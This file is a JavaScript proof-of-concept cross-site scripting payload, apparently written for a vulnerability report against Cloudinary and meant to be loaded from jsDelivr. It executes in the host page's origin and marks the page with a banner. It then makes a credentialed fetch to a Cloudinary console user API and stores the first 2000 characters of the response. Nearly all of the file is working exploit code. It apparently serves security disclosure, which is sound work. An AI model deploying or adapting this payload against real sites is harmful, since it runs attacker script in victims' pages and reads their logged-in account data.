/*
 * Authorized-use PoC payload only.
 * This file is served through jsDelivr's /gh/ namespace purely to demonstrate
 * script execution in the origin of a page that loads it. Do not use it against
 * any system you are not explicitly authorized to test.
 */
(function () {
  "use strict";

  window.__CLD_XSS__ = {
    origin: location.origin,
    href: location.href,
    at: new Date().toISOString()
  };
  document.title = "XSS on " + location.origin;

  function banner(text) {
    var d = document.getElementById("cld-xss-marker");
    if (!d) {
      d = document.createElement("div");
      d.id = "cld-xss-marker";
      d.style.cssText =
        "position:fixed;z-index:2147483647;top:0;left:0;right:0;" +
        "background:#b00020;color:#fff;padding:12px;font:14px monospace";
      document.body.appendChild(d);
    }
    d.textContent = text;
  }

  banner("ARBITRARY JS EXECUTED on " + location.origin);

  /*
   * Optional second half: credentialed, same-site cross-origin read.
   * Adjust the path to match the exact request proven in the report.
   * Fails harmlessly when the visitor has no console session.
   */
  fetch("https://gw.console.cloudinary.com/console/api/v1/user", {
    credentials: "include"
  })
    .then(function (r) {
      return r.text().then(function (t) {
        return { status: r.status, body: t.slice(0, 2000) };
      });
    })
    .then(function (res) {
      window.__CLD_CONSOLE__ = res;
      banner(
        "ARBITRARY JS EXECUTED on " + location.origin +
        " | console HTTP " + res.status
      );
    })
    .catch(function (e) {
      window.__CLD_CONSOLE_ERROR__ = String(e);
    });
})();
